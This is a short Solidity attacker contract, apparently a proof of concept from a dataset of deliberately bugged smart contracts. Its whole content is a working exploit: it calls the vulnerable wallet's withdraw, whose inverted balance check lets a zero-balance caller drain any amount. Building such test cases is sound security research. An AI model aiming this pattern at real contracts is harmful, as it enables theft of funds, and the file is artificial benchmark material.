pragma solidity ^0.4.24;
import "../dataset/access_control/wallet_04_confused_sign.sol";

contract WalletAttacker {
    Wallet public wallet;

    constructor(address _wallet) public {
        wallet = Wallet(_wallet);
    }

    // Attacker has zero balance in the wallet, but the bugged `withdraw`
    // only requires amount >= balances[msg.sender] (0), so any amount passes.
    function attack(uint256 amount) public {
        wallet.withdraw(amount);
    }

    function() public payable {}
}
